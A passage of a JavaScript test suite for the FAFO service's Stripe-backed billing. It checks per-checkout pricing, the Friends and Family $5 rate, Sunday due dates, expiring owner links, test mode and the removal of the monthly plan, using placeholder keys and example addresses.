    assert.equal(doneOf((await billPost(billLink, { action: "add", key: umaHash, b: ub, store: "costco", order: "CO-ADD-1", date: today })).location), "Added Costco #CO-ADD-1 to their invoice.");
    assert.deepEqual(dbRows("SELECT order_no, store, store_name, key_hash, source FROM billing_lines WHERE order_no LIKE 'CO-%' ORDER BY order_no"), ["CO-ADD-1", "CO-PASTE-1", "CO-PASTE-2"]
      .map((no) => ({ order_no: no, store: "costco", store_name: "Costco", key_hash: umaHash, source: "owner" })));
    assert.equal(errOf((await billPost(billLink, { action: "add", key: umaHash, b: ub, store: "walmart", order: "CO-ADD-2", date: today })).location), null, "another store's key is Target's, as before");
    assert.deepEqual(dbRows("SELECT store FROM billing_lines WHERE order_no = 'CO-ADD-2'"), [{ store: "target" }]);
  });
  await test("Billing page: the link lasts 24 hours, and 10 are asked a day; the admin summary", async () => {
    const d = await (await adminGet("/admin/billing")).json();
    assert.deepEqual([d.on, d.mode, d.alertsSeen.last4, typeof d.prices.live.base, d.plans.monthly, d.prices.checkout, d.prices.family, d.offered], [true, "live", bobKey.slice(-4), "string", 1, 1000, 500, ["checkout", "monthly"]]);
    assert.deepEqual([typeof d.familyFrom.live, typeof d.dueSunday], ["number", "number"]);
    assert.ok(d.owed.owed > 0 && d.people.n >= 2);
    assert.equal((await fetch(BASE + "/admin/billing")).status, 401);
    const id = billLink.match(/\/billing\/list\/([^?]+)/)[1];
    sqlRun(`UPDATE billing_lists SET created_at = created_at - ${25 * 3600 * 1000} WHERE id = '${id}'`);
    const late = await fetchOnce(billLink);
    assert.equal(late.status, 410); assert.match(await late.text(), /This link has expired\. Ask again from FAFO: Settings → Billing\./);
    assert.equal((await billPost(billLink, { action: "family", key: umaHash })).status, 410, "and changes nothing");
    let n = dbRows(`SELECT COUNT(*) AS n FROM billing_lists WHERE key_hash = '${hashOf(bobKey)}' AND created_at > ${Date.now() - 86400000}`)[0].n;
    while (n < 10) { assert.equal((await api("/billing/list", bobKey, { name: "Owner" })).status, 200); n++; }
    const before = webhookPosts.length;
    assert.equal((await api("/billing/list", bobKey, { name: "Owner" })).status, 429);
    assert.equal(webhookPosts.length, before, "nothing posted");
  });
  await test("where Stripe sends the buyer back: paid, plan on, processing, no payment, and Back to FAFO for the web version", async () => {
    const paid = [...sx.sessions.values()].find((s) => s.mode === "payment" && s.payment_status === "paid"), plan = [...sx.sessions.values()].find((s) => s.subscription === sub2.id);
    const page = async (q) => { const r = await fetchOnce(BASE + "/billing/done" + q); return { status: r.status, text: unescape(await r.text()) }; };
    assert.match((await page(`?s=${paid.id}`)).text, /<h2>Payment received<\/h2><p>Go back to the FAFO app\. It updates by itself\.<\/p>/);
    assert.match((await page(`?s=${plan.id}&w=0`)).text, /<h2>Your monthly plan is on<\/h2><p>You can close this tab and go back to FAFO\.<\/p>[\s\S]*Back to FAFO[\s\S]*https:\/\/app\.fafoaco\.com\//);
    assert.match((await page("?s=cs_test_unknown999")).text, /<h2>Payment is processing<\/h2>/);
    assert.match((await page("?c=1")).text, /<h2>No payment was made<\/h2><p>Go back to the FAFO app\. It updates by itself\.<\/p>/);
  });
  await test("switching to pay per checkout while a monthly payment has failed ends the plan now; the channel hears it's pay per checkout", async () => {
    const before = webhookPosts.length;
    const failed = sxRenew(sub2);
    failed.status = "open"; sub2.status = "past_due";
    assert.equal(await hook("invoice.payment_failed", { id: failed.id, object: "invoice", parent: { type: "subscription_details", subscription_details: { subscription: sub2.id } } }), 200);
    const r = await api("/billing/plan", tessKey, { plan: "checkout" });
    assert.equal(r.status, 200);
    const st = await r.json();
    assert.deepEqual([st.plan, st.nextPlan, st.sub, st.block], ["checkout", null, null, null]);
    assert.equal(lastStripe("DELETE", `/v1/subscriptions/${sub2.id}`).idem, `subcancel:${sub2.id}`);
    assert.deepEqual(posts(before), ["⚠️ **Tess**'s monthly payment failed · about 2 slots out", "🗓️ **Tess**'s monthly plan ended · pay per checkout · about 2 slots out"]);
  });
  await test("a billing error (a D1 table gone) never fails /alerts, /pull or /submissions", async () => {
    const tables = ["billing_lines", "billing_accounts", "billing_pulled", "billing_people", "billing_line_basis"];
    for (const t of tables) sqlRun(`ALTER TABLE ${t} RENAME TO ${t}_away`);
    try {
      const a = await api("/alerts", bobKey, { events: [billEv({ account: umaAcct, orderNo: "ERR-1" }), billEv({ account: umaAcct, orderNo: "ERR-2", stage: "canceled" })] });
      assert.equal(a.status, 200); assert.deepEqual(await a.json(), { ok: true, sent: 2, already: 0, unknown: 0 });
      const s = await submit(ginaKey, [ownFile([["Gina Err", "gina.err@example.com"]]), loginsFile(["gina.err@example.com"])], { name: "Gina", on: 30 });
      assert.equal(s.status, 200, await s.clone().text());
      const p = await api("/pull", ginaKey, { keyId: "CSV", name: "Gina", batch: "ue" + rid(), slots: [{ store: "Target", profile: "Gina Err", email: "gina.err@example.com" }] });
      assert.equal(p.status, 200);
    } finally { for (const t of tables) sqlRun(`ALTER TABLE ${t}_away RENAME TO ${t}`); }
    assert.equal(await lineOf(umaKey, "ERR-1"), undefined, "nothing billed meanwhile");
    await alerts([billEv({ account: umaAcct, orderNo: "ERR-3" })]);
    assert.equal((await lineOf(umaKey, "ERR-3")).state, "due", "and billing goes on once it's back");
  });

  console.log("\nPayments in test mode (a key without _live_)");
  stopWorker(workers.pop());
  await new Promise((r) => setTimeout(r, 1500));
  await startWorker("billing-test", APPROVAL_PORT - 1, ["REQUIRE_APPROVAL=", "REQUIRED_GUILD_ID=", "BILLING_MONTHLY=", "MIN_ACCOUNT_AGE_DAYS=0", ...STRIPE, "STRIPE_SECRET_KEY=fake_test_key_not_real"], "approval");
  await test("test mode reaches only testers (and the owner's FAFO); live rows never show in it", async () => {
    assert.deepEqual(await billOf(tessKey), { on: false });
    assert.deepEqual(await billOf(umaKey), { on: false });
    assert.equal((await billOf(bobKey)).exempt, "owner", "the owner can still open billing");
    assert.ok(dbRows("SELECT v FROM billing_config WHERE k = 'on_since:test'").length, "test mode's own start");
    assert.ok(dbRows("SELECT v FROM billing_config WHERE k = 'family_from:test'").length, "and when it charged Friends and Family");
    assert.equal((await submit(umaKey, [ownFile([["Uma One", "uma.one@example.com"]])], { on: 3, name: "Uma" })).status, 200, "not a tester: never refused");
    assert.deepEqual(await (await api("/slots/limit", tessKey)).json().then((x) => [x.limit, x.plan]), [20, undefined], "no monthly plan in test mode");
    const r = await api("/billing/list", bobKey, { name: "Owner" });
    assert.equal(r.status, 429, "the day's 10 links are used up (any mode)");
    sqlRun(`UPDATE billing_lists SET created_at = created_at - ${86400000} WHERE key_hash = '${hashOf(bobKey)}'`);
    assert.equal((await api("/billing/list", bobKey, { name: "Owner" })).status, 200);
    const link = webhookPosts.at(-1).content.match(/\((http[^)]+)\)/)[1];
    const html = unescape(await (await fetchOnce(link)).text());
    assert.ok(html.includes("Test mode: only testers are charged"));
    const b = umaHash.slice(0, 16);
    assert.ok(unescape(await (await fetchOnce(`${link}&b=${b}`)).text()).includes('value="tester">Tester<'));
    assert.match(doneOf((await billPost(link, { action: "tester", key: umaHash, b })).location), /^Marked as a tester/);
    const st = await billOf(umaKey);
    assert.deepEqual([st.on, st.mode, st.exempt, st.plan, st.lines, st.block], [true, "test", null, null, [], { reason: "no-plan", text: "Pick a plan to submit." }], "approved before test mode, but a tester");
    assert.equal((await submit(umaKey, [ownFile([["Uma One", "uma.one@example.com"]])], { on: 3 })).status, 402);
    // Billing reaches a tester from when they were marked: an order from before then isn't theirs to pay (even with test
    // mode on for days).
    const since = dbRows("SELECT v FROM billing_config WHERE k = 'on_since:test'")[0].v, twoDaysAgo = new Date(Date.now() - 2 * 86400000).toISOString().slice(0, 10);
    sqlRun(`UPDATE billing_config SET v = '${Date.now() - 5 * 86400000}' WHERE k = 'on_since:test'`);
    try {
      assert.equal(errOf((await billPost(link, { action: "add", key: umaHash, b, store: "target", order: "TM-OLD-1", date: twoDaysAgo })).location), "Not added: from before you charged them (friends and family then).");
    } finally { sqlRun(`UPDATE billing_config SET v = '${since}' WHERE k = 'on_since:test'`); }
    assert.equal(await hook("checkout.session.completed", sx.sessions.values().next().value), 200, "a live event in test mode: nothing");
    await billPost(link, { action: "untester", key: umaHash, b });
    assert.deepEqual(await billOf(umaKey), { on: false });
  });

  console.log("\nPayments without the monthly plan, and the price per checkout (2026-11-12)");
  stopWorker(workers.pop());
  await new Promise((r) => setTimeout(r, 1500));
  // As the worker runs now: BILLING_MONTHLY isn't "on", since the owner removed the monthly plan ("Remove $25 plan completely").
  // Passed empty, as REQUIRE_APPROVAL is, so these run with the plan off even once wrangler.toml turns it back on.
  await startWorker("billing-off", APPROVAL_PORT + 10, ["REQUIRE_APPROVAL=", "REQUIRED_GUILD_ID=", "BILLING_MONTHLY=", "MIN_ACCOUNT_AGE_DAYS=0", ...STRIPE, "STRIPE_SECRET_KEY=fake_live_key_not_real"], "approval");
  const NO_MONTHLY = { error: "The monthly plan isn't offered any more." }, NO_PLAN = { reason: "no-plan", text: "Pick a plan to submit." };
  const basePrice = () => [...sx.prices.values()].find((x) => x.lookup_key === "fafo_monthly_base").id;
  // A worker just deployed (a fresh isolate here) less than an hour after the move onto the Sunday rule began: its first
  // request moves the lines written since 10 minutes before then (as a worker from before could still have written 3-day due
  // dates meanwhile); the admin summary moves every unpaid line. These lines are no buyer's.
  await test("the Sunday rule for lines from before: each unpaid one (waived too) goes to the end of the Sunday on or after its due date, never earlier; paid ones stay; doing it again changes nothing", async () => {
    const now = Date.now(), marker = now - 5 * 60000, ghost = "f".repeat(64);
    const row = (no, created, due, extra = {}) => `('m${rid().slice(0, 10)}', '${ghost}', 'live', 'target', '${no}', '${today}', 'owner', 500, ${created}, ${due}, ${extra.paid || "NULL"}, ${extra.waived || "NULL"})`;
    const old = { "MV-NEW": now + 2 * DAY + 12345, "MV-WAIVED": now - 20 * DAY + 777, "MV-OLD": now - 3 * DAY + 4242, "MV-PAID": now + 2 * DAY + 99, "MV-SUNDAY": DUE.sundayEndAfter(today) };
    sqlRun(`INSERT INTO billing_lines (id, key_hash, mode, store, order_no, order_at, source, amount, created_at, due_at, paid_at, waived_at) VALUES
      ${row("MV-NEW", now, old["MV-NEW"])}, ${row("MV-WAIVED", now, old["MV-WAIVED"], { waived: now })}, ${row("MV-OLD", marker - 20 * 60000, old["MV-OLD"])},
      ${row("MV-PAID", now, old["MV-PAID"], { paid: now })}, ${row("MV-SUNDAY", now, old["MV-SUNDAY"])}`);
    sqlRun(`INSERT INTO billing_config (k, v, updated_at) VALUES ('due_sunday', '${marker}', ${marker}) ON CONFLICT (k) DO UPDATE SET v = excluded.v, updated_at = excluded.updated_at`);
    const lines = () => Object.fromEntries(dbRows("SELECT id, order_no, due_at FROM billing_lines").map((x) => [x.order_no + "|" + x.id, x.due_at]));
    const changed = (a, b) => Object.keys(b).filter((k) => a[k] !== b[k]).map((k) => k.split("|")[0]).sort();
    const due = (no) => dbRows(`SELECT due_at FROM billing_lines WHERE order_no = '${no}' AND key_hash = '${ghost}'`)[0].due_at;
    const s0 = lines();
    assert.equal((await billOf(umaKey)).on, true);
    const s1 = lines();
    assert.deepEqual(changed(s0, s1), ["MV-NEW", "MV-WAIVED"], "only lines from since 10 minutes before it began, and not one already on a Sunday's end");
    for (const no of ["MV-NEW", "MV-WAIVED"]) {
      assert.equal(due(no), DUE.sundayEndOnOrAfter(old[no]), no);
      assert.ok(due(no) >= old[no] && due(no) - old[no] < 8 * DAY, `${no}: never earlier, and within a week`);
      assert.equal(due(no) % 1000, 999, `${no}: the last millisecond of the Sunday`);
    }
    // The admin summary does it for every unpaid line, and notes it (as a deploy's first request would with no marker yet).
    sqlRun("DELETE FROM billing_config WHERE k = 'due_sunday'");
    const d = await (await adminGet("/admin/billing")).json();
    const s2 = lines();
    assert.deepEqual(changed(s1, s2), ["MV-OLD"], "the rest of the unpaid lines are on Sundays' ends already");
    assert.equal(due("MV-OLD"), DUE.sundayEndOnOrAfter(old["MV-OLD"]));
    assert.ok(due("MV-OLD") >= old["MV-OLD"]);
    assert.deepEqual([due("MV-PAID"), due("MV-SUNDAY")], [old["MV-PAID"], old["MV-SUNDAY"]], "a paid line is left as it was; a Sunday's end is its own");
    assert.ok(Math.abs(d.dueSunday - Date.now()) < 120000, "noted when");
    await (await adminGet("/admin/billing")).json();
    assert.deepEqual(changed(s2, lines()), [], "again: nothing changes");
    const off = dbRows("SELECT order_no, due_at FROM billing_lines WHERE paid_at IS NULL").filter((x) => DUE.sundayEndOnOrAfter(x.due_at) !== x.due_at);
    assert.deepEqual(off, [], "every unpaid line is due at a Sunday's end");
    sqlRun(`UPDATE billing_config SET v = '${Date.now() - 2 * 3600000}' WHERE k = 'due_sunday'`);
    sqlRun(`DELETE FROM billing_lines WHERE key_hash = '${ghost}'`);
  });
  let xiaKey, xiaHash, xiaCus;
  await test("no monthly plan: GET /billing offers pay per checkout only; the monthly plan, its extra 15 slots and Resume are refused (409), with no call to Stripe", async () => {
    xiaKey = await newBuyer("xia"); xiaHash = hashOf(xiaKey);
    const st = await billOf(xiaKey);
    assert.deepEqual([st.exempt, st.plans, st.plan, st.block, st.prices.checkout], [null, ["checkout"], null, NO_PLAN, 1000]);
    assert.deepEqual([st.prices.monthly, st.prices.extra], [2500, 2500], "still there for a page showing a plan already going");
    const n = stripeCalls.length;
    const plan = await api("/billing/plan", xiaKey, { plan: "monthly" });
    assert.deepEqual([plan.status, await plan.json()], [409, NO_MONTHLY]);
    for (const body of [{ kind: "monthly", extras: 0, on: 2 }, { kind: "monthly", extras: 1, on: 2 }, { kind: "extras", extras: 1, on: 2 }, { kind: "extras", extras: 0, on: 2 }, { kind: "resume" }])
      assert.deepEqual(await checkout(xiaKey, body), { status: 409, body: NO_MONTHLY }, JSON.stringify(body));
    assert.equal(stripeCalls.length, n, "Stripe never asked");
    assert.equal((await api("/billing/plan", xiaKey, { plan: "weekly" })).status, 400);
    assert.deepEqual((await (await adminGet("/admin/billing")).json()).offered, ["checkout"]);
  });
  await test("no monthly plan: one picked and never paid for, or with no subscription left, is no plan (never stuck being set up); pay per checkout takes its place", async () => {
    // Picked on an older FAFO and never paid: Stripe has it as being set up.
    xiaCus = "cus_" + rid().slice(0, 14);
    sx.customers.set(xiaCus, { id: xiaCus, object: "customer", name: "xia", metadata: { fafo_license: xiaHash } });
    const stuck = sxSub(xiaCus, [basePrice()], { fafo_license: xiaHash }, { status: "incomplete" });
    assert.equal(await hook("customer.subscription.created", stuck), 200);
    assert.equal(dbRows(`SELECT sub_id FROM billing WHERE key_hash = '${xiaHash}' AND mode = 'live'`)[0].sub_id, stuck.id);
    const st = await billOf(xiaKey);
    assert.deepEqual([st.plan, st.block, st.sub], [null, NO_PLAN, null], "not setting-up, which they couldn't finish (an older FAFO offers Finish payment for a sub shown)");
    const asked = stripeCalls.filter((x) => x.path === "/v1/invoices").length;
    const fin = await checkout(xiaKey, { kind: "invoice" });
    assert.deepEqual([fin.status, fin.body.error, fin.body.plan, fin.body.block], [409, NO_MONTHLY.error, null, NO_PLAN], "paying its first invoice would start the plan");
    assert.equal(stripeCalls.filter((x) => x.path === "/v1/invoices").length, asked, "Stripe never asked for its invoice");
    const r = await submit(xiaKey, [ownFile([["Xia Own", "xia.own@example.com"]]), loginsFile(["xia.own@example.com"])], { name: "Xia", on: 1 });
    assert.equal(r.status, 402); assert.equal((await r.json()).billing.reason, "no-plan");
    Object.assign(stuck, { status: "incomplete_expired", ended_at: sxNow() });
    assert.equal(await hook("customer.subscription.deleted", stuck), 200);
    // A monthly plan with no subscription at all, set to end into pay per checkout.
    sqlRun(`UPDATE billing SET plan = 'monthly', next_plan = 'checkout', sub_id = NULL WHERE key_hash = '${xiaHash}' AND mode = 'live'`);
    const gone = await billOf(xiaKey);
    assert.deepEqual([gone.plan, gone.nextPlan, gone.sub, gone.block], [null, null, null, NO_PLAN]);
    assert.deepEqual(await (await api("/slots/limit", xiaKey)).json().then((x) => [x.limit, x.canRequest, x.plan]), [20, true, undefined], "they ask you for slots as anyone does");
    const p = await (await api("/billing/plan", xiaKey, { plan: "checkout" })).json();
    assert.deepEqual([p.plan, p.nextPlan, p.block, p.plans], ["checkout", null, null, ["checkout"]]);
  });
  await test("no monthly plan: one already going carries on (covered, its 10 slots, a failed payment paid on Stripe's page, Cancel), with no extra slots or Resume; once it ends they ask for slots as anyone does", async () => {
    const sub = sxSub(xiaCus, [basePrice()], { fafo_license: xiaHash });
    assert.equal(await hook("customer.subscription.created", sub), 200);
    const st = await billOf(xiaKey);
    assert.deepEqual([st.plan, st.sub.status, st.sub.slots, st.block, st.plans], ["monthly", "active", 10, null, ["checkout"]]);
    assert.deepEqual(await (await api("/slots/limit", xiaKey)).json(), { limit: 10, request: null, canRequest: false, plan: "monthly", discord: "xia" });
    const req = await api("/slots/request", xiaKey, { requested: 30 });
    assert.deepEqual([req.status, await req.json()], [409, { error: "Your monthly plan has 10 slots" }]);
    const perStore = await api("/slots/request", xiaKey, { stores: { target: 30 } });
    assert.deepEqual([perStore.status, await perStore.json()], [409, { error: "Your monthly plan has 10 slots" }], "a request per store too (page 1.9.158)");
    // Covered: an order on an account given to them isn't billed. More slots on than the plan has are refused.
    sqlRun(`INSERT OR IGNORE INTO accounts (store, email, email_norm, password, added_at, offer_id) VALUES ('*', 'bill.pool9@example.com', 'bill.pool9@example.com', 'Sample-Pw-9', ${Date.now()}, 'test')`);
    const sent = await submit(xiaKey, [ownFile([["Xia Given", ""]], 1)], { name: "Xia", on: 1 });
    assert.equal(sent.status, 200, await sent.clone().text());
    const acct = dbRows(`SELECT email FROM accounts WHERE key_hash = '${xiaHash}' AND store = 'target' AND profile = 'Xia Given'`)[0].email;
    assert.equal((await alerts([billEv({ account: acct, orderNo: "XM-1" })])).sent, 1);
    assert.equal(await lineOf(xiaKey, "XM-1"), undefined, "covered by their plan");
    const over = await submit(xiaKey, [ownFile([["Xia Own", "xia.own@example.com"]]), loginsFile(["xia.own@example.com"])], { name: "Xia", on: 11 });
    assert.deepEqual([over.status, (await over.json()).billing], [402, { reason: "over-limit", slots: 10, on: 11 }]);
    for (const body of [{ kind: "extras", extras: 1, on: 2 }, { kind: "resume" }]) assert.deepEqual(await checkout(xiaKey, body), { status: 409, body: NO_MONTHLY }, JSON.stringify(body));
    // A renewal that fails turns Submit off until it's paid on Stripe's page, as before.
    const renewal = sxRenew(sub), invEv = { id: renewal.id, object: "invoice", parent: { type: "subscription_details", subscription_details: { subscription: sub.id } } };
    renewal.status = "open"; sub.status = "past_due";
    assert.equal(await hook("invoice.payment_failed", invEv), 200);
    assert.deepEqual((await billOf(xiaKey)).block, { reason: "past-due", text: "Your monthly payment didn't go through." });
    assert.deepEqual(await checkout(xiaKey, { kind: "invoice" }), { status: 200, body: { url: renewal.hosted_invoice_url } });
    renewal.status = "paid"; sub.status = "active";
    assert.equal(await hook("invoice.paid", invEv), 200);
    assert.equal((await billOf(xiaKey)).block, null);
    const end = await checkout(xiaKey, { kind: "cancel" });
    assert.deepEqual([end.status, end.body.plan, end.body.nextPlan, end.body.sub.cancelAtEnd], [200, "monthly", null, true]);
    assert.equal(lastStripe("POST", `/v1/subscriptions/${sub.id}`).params.cancel_at_period_end, "true");
    assert.deepEqual(await checkout(xiaKey, { kind: "resume" }), { status: 409, body: NO_MONTHLY }, "one set to end can't be kept going");
    assert.equal((await alerts([billEv({ account: acct, orderNo: "XM-2" })])).sent, 1);
    assert.equal(await lineOf(xiaKey, "XM-2"), undefined, "still covered until it ends");
    // It ends (they didn't pick what comes after): no plan, and the slots you approved again at once, not the plan's for 30 days.
    Object.assign(sub, { status: "canceled", ended_at: sxNow() });
    assert.equal(await hook("customer.subscription.deleted", sub), 200);
    const after = await billOf(xiaKey);
    assert.deepEqual([after.plan, after.sub, after.block], [null, null, NO_PLAN]);
    assert.deepEqual(await (await api("/slots/limit", xiaKey)).json().then((x) => [x.limit, x.canRequest, x.plan]), [20, true, undefined]);
  });
  let offLink;
  const priceRow = () => dbRows("SELECT v FROM billing_config WHERE k = 'price:checkout'");
  const BAD_PRICE = "Not saved: type a price from $1 to $100 in dollars, like 5 or 7.50.";
  await test("the Billing page's price when the amount isn't known: the box shows $10 (the hint says Friends and Family always pay $5); anything but $1 to $100 in dollars and cents is refused, the same price changes nothing, and only the owner's link can change it", async () => {
    assert.equal((await api("/billing/list", tessKey, { name: "Tess" })).status, 403, "only the owner's FAFO gets the page");
    assert.equal((await api("/billing/list", bobKey, { name: "Owner" })).status, 200);
    offLink = webhookPosts.at(-1).content.match(/\((http[^)]+)\)/)[1];
    const html = unescape(await (await fetchOnce(offLink)).text());
    assert.ok(html.includes(`<p class="small">A checkout is ${TIER_WORDS}, due by the end of the Sunday after it (Eastern time; free if the store cancels it first). Friends and Family pay $5 per checkout, due the same way. When FAFO can't tell an order's amount, it's $10. Buyers you approved`), html.slice(0, 3000));
    assert.ok(!/a month|monthly plan isn't offered/.test(html), "no monthly plan offered, and no one on one");
    assert.ok(BOX_RE("10\\.00").test(html), html.slice(0, 4000));
    assert.ok(!html.includes("Price per checkout"), "the box is the price when the amount isn't known now");
    const before = webhookPosts.length;
    for (const price of ["abc", "", "0.99", "0", "100.01", "101", "5.555", "-5", "1e3", "5,00", "$", "10 dollars", "1000"]) {
      const r = await billPost(offLink, { action: "price", price });
      assert.deepEqual([r.status, errOf(r.location)], [303, BAD_PRICE], JSON.stringify(price));
    }
    for (const price of ["10", "10.00", "$10", " 10.0 "]) assert.equal(doneOf((await billPost(offLink, { action: "price", price })).location), "The price when the amount isn't known is already $10.", JSON.stringify(price));
    assert.deepEqual(priceRow(), [{ v: "1000" }], "nothing written (the $10 the first request saved)");
    assert.equal(webhookPosts.length, before, "nothing posted");
    assert.equal((await billPost(offLink.replace(/t=[^&]+/, "t=wrong"), { action: "price", price: "20" })).status, 404, "the page is the owner's, by its link");
    assert.deepEqual(priceRow(), [{ v: "1000" }]);
    assert.equal((await billOf(umaKey)).prices.checkout, 1000);
  });
  await test("changing the price when the amount isn't known: the channel hears once, new checkouts with no amount take it (an order alert, a buyer's FAFO, Add a checkout), ones with an amount keep their tier, and ones already on an invoice keep theirs", async () => {
    const ub = umaHash.slice(0, 16);
    assert.deepEqual(await lineOf(umaKey, "OWN-9001").then((l) => [l.amount, l.state]), [1000, "due"]);
    const before = webhookPosts.length;
    assert.equal(doneOf((await billPost(offLink, { action: "price", price: "$12" })).location), "The price when the amount isn't known is $12 now, for checkouts from now on.");
    assert.deepEqual(posts(before), ["💲 Price when the amount isn't known: $10 → $12 (from now on; checkouts already on an invoice keep their price)"]);
    assert.deepEqual(priceRow(), [{ v: "1200" }]);
    assert.equal(doneOf((await billPost(offLink, { action: "price", price: "12.00" })).location), "The price when the amount isn't known is already $12.");
    assert.equal(webhookPosts.length, before + 1, "the same price again posts nothing");
    const st = await billOf(umaKey);
    assert.deepEqual([st.prices.checkout, st.prices.unknown, st.prices.tiers, st.lines.find((l) => l.orderNo === "OWN-9001").amount], [1200, 1200, TIERS, 1000], "one already on the invoice keeps its price");
    assert.deepEqual(await adminGet("/admin/billing").then((r) => r.json()).then((d) => [d.prices.checkout, d.prices.unknown, d.prices.tiers]), [1200, 1200, TIERS]);
    await alerts([billNo({ account: umaAcct, orderNo: "UG-P12" }), billEv({ account: umaAcct, orderNo: "UG-P12-TOTAL" })]);
    const rep = await (await api("/billing/checkouts", umaKey, { orders: [{ account: "both.own@example.com", store: "target", orderNo: "UO-P12", at: today, stage: "placed" }] })).json();
    assert.equal(rep.added, 1);
    assert.equal(doneOf((await billPost(offLink, { action: "add", key: umaHash, b: ub, store: "target", order: "OWN-P12", date: today })).location), "Added Target #OWN-P12 to their invoice.");
    const now = await billOf(umaKey), amt = (no) => now.lines.find((l) => l.orderNo === no).amount;
    assert.deepEqual([amt("UG-P12"), amt("UO-P12"), amt("OWN-P12"), amt("OWN-9001"), amt("UG-P12-TOTAL")], [1200, 1200, 1200, 1000, 1000], "with an amount (its total), its tier, whatever the box says");
    // In cents too, and lower again (the box takes $1 to $100); checkouts from before keep theirs.
    const n = webhookPosts.length;
    assert.equal(doneOf((await billPost(offLink, { action: "price", price: "7.5" })).location), "The price when the amount isn't known is $7.50 now, for checkouts from now on.");
    assert.deepEqual(posts(n), ["💲 Price when the amount isn't known: $12 → $7.50 (from now on; checkouts already on an invoice keep their price)"]);
    await alerts([billNo({ account: umaAcct, orderNo: "UG-P750" })]);
    const last = await billOf(umaKey);
    assert.deepEqual([last.prices.checkout, last.lines.find((l) => l.orderNo === "UG-P750").amount, last.lines.find((l) => l.orderNo === "UG-P12").amount], [750, 750, 1200]);
    const html = unescape(await (await fetchOnce(offLink)).text());
    assert.ok(html.includes("When FAFO can't tell an order's amount, it's $7.50.") && BOX_RE("7\\.50").test(html), html.slice(0, 3000));
  });
  // A line's basis rows (billing_line_basis), and its amount with what GET /billing says it was priced on.
  const basisRows = (no, hash = umaHash) => dbRows(`SELECT b.basis, b.basis_from, b.total FROM billing_line_basis b JOIN billing_lines l ON l.id = b.line_id
    WHERE l.order_no = '${no}' AND l.key_hash = '${hash}'`);
  const priced = (st, no) => { const l = st.lines.find((x) => x.orderNo === no); return l ? [l.amount, l.basis, l.basisFrom] : null; };
  const famRow = () => dbRows("SELECT v FROM billing_config WHERE k = 'price:family'");
  const vicLines = (no) => dbRows(`SELECT amount FROM billing_lines WHERE key_hash = '${hashOf(vicKey)}' AND order_no = '${no}'`).map((x) => x.amount);
  const vicAcct = () => dbRows(`SELECT email FROM accounts WHERE key_hash = '${hashOf(vicKey)}' AND store = 'target' AND profile = 'Vic Fam'`)[0].email;
  await test("Friends and Family always pay $5 on every path: an order alert, their FAFO's report, Add a checkout and pasted lines; everyone else's with no amount the price when it isn't known ($7.50 now)", async () => {
    const vicHash = hashOf(vicKey), vb = vicHash.slice(0, 16);
    await alerts([billEv({ account: vicAcct(), orderNo: "VF-A1" })]);
    assert.equal((await (await api("/billing/checkouts", vicKey, { orders: [{ account: "vic.own@example.com", store: "target", orderNo: "VF-A2", at: today, stage: "placed" }] })).json()).added, 1);
    assert.equal(doneOf((await billPost(offLink, { action: "add", key: vicHash, b: vb, store: "target", order: "VF-A3", date: today })).location), "Added Target #VF-A3 to their invoice.");
    const paste = [`Target VF-PASTE-4 vic.own@example.com ${today}`, `Target UO-PASTE-5 uma.one@example.com ${today}`].join("\n");
    const pasted = await billPost(offLink, { action: "paste-add", paste, store: "target", date: today });
    assert.deepEqual([doneOf(pasted.location), errOf(pasted.location)], ["Added 2 checkouts.", null]);
    const vic = await billOf(vicKey), amt = (st, no) => st.lines.find((l) => l.orderNo === no).amount;
    assert.deepEqual(["VF-A1", "VF-A2", "VF-A3", "VF-PASTE-4"].map((no) => amt(vic, no)), [500, 500, 500, 500], "Friends and Family's $5");
    // Each has a basis row saying it's Friends and Family's: the alert's with its amount (its $59.98 total, less the most tax
    // can be), kept for information, and those with no amount known (their FAFO's report, Add and Paste without one) 0, sent
    // as null, so they read "Friends and Family price", never "amount not known" (the second review).
    for (const [no, basis] of [["VF-A1", 5379], ["VF-A2", 0], ["VF-A3", 0], ["VF-PASTE-4", 0]]) {
      const l = vic.lines.find((x) => x.orderNo === no);
      assert.deepEqual([l.amount, l.basis, l.basisFrom, l.basisTotal], [500, basis || null, "family", null], no);
      assert.deepEqual(basisRows(no, vicHash), [{ basis, basis_from: "family", total: "" }], no);
    }
    assert.deepEqual([vic.exempt, vic.family, vic.prices.checkout, vic.prices.family, vic.plans], [null, true, 500, 500, ["checkout"]]);
    const uma = await billOf(umaKey);
    assert.deepEqual([amt(uma, "UO-PASTE-5"), uma.family, uma.prices.checkout, uma.prices.family], [750, false, 750, 500], "the price when the amount isn't known");
    for (const body of [{ kind: "monthly", extras: 0, on: 2 }, { kind: "extras", extras: 1, on: 2 }])
      assert.deepEqual(await checkout(vicKey, body), { status: 409, body: { error: "Friends and Family pay per checkout." } }, JSON.stringify(body));
  });
  const FAM_FIXED = "Friends and Family always pay $5 per checkout.";
  await test("Friends and Family's price is always $5: the Billing page has no box for it, a Save from a page opened before (action=price-family) writes and posts nothing, and a price:family row in the database changes nothing", async () => {
    const vicHash = hashOf(vicKey), vb = vicHash.slice(0, 16);
    let html = unescape(await (await fetchOnce(offLink)).text());
    assert.ok(html.includes("due by the end of the Sunday after it (Eastern time; free if the store cancels it first). Friends and Family pay $5 per checkout, due the same way. When FAFO can't tell an order's amount, it's $7.50."), html.slice(0, 3000));
    assert.ok(!/price-family|Friends and Family price/.test(html), "no box for it");
    assert.ok(/@vic[^<]*<br><span[^>]*>License …\w{4}<\/span><\/td>\s*<td>Friends and Family · \$5 per checkout<\/td>/.test(html));
    const before = webhookPosts.length, famFrom0 = dbRows("SELECT v FROM billing_config WHERE k = 'family_from:live'")[0].v;
    for (const price of ["3", "0", "5", "abc", ""]) {
      const r = await billPost(offLink, { action: "price-family", price });
      assert.deepEqual([r.status, errOf(r.location), doneOf(r.location)], [303, FAM_FIXED, null], JSON.stringify(price));
    }
    assert.equal((await billPost(offLink.replace(/t=[^&]+/, "t=wrong"), { action: "price-family", price: "3" })).status, 404, "only the owner's link");
    assert.deepEqual([famRow(), webhookPosts.length, dbRows("SELECT v FROM billing_config WHERE k = 'family_from:live'")[0].v], [[], before, famFrom0], "nothing written, nothing posted");
    // A price:family row (1.9.144's box wrote one before it went) is never read: $3, or $0, which once meant not charged.
    for (const v of ["300", "0"]) {
      sqlRun(`INSERT INTO billing_config (k, v, updated_at) VALUES ('price:family', '${v}', ${Date.now()}) ON CONFLICT (k) DO UPDATE SET v = excluded.v, updated_at = excluded.updated_at`);
      const no = "VF-ROW-" + v;
      await alerts([billEv({ account: vicAcct(), orderNo: no })]);
      assert.deepEqual(vicLines(no), [500], `${v}: still $5`);
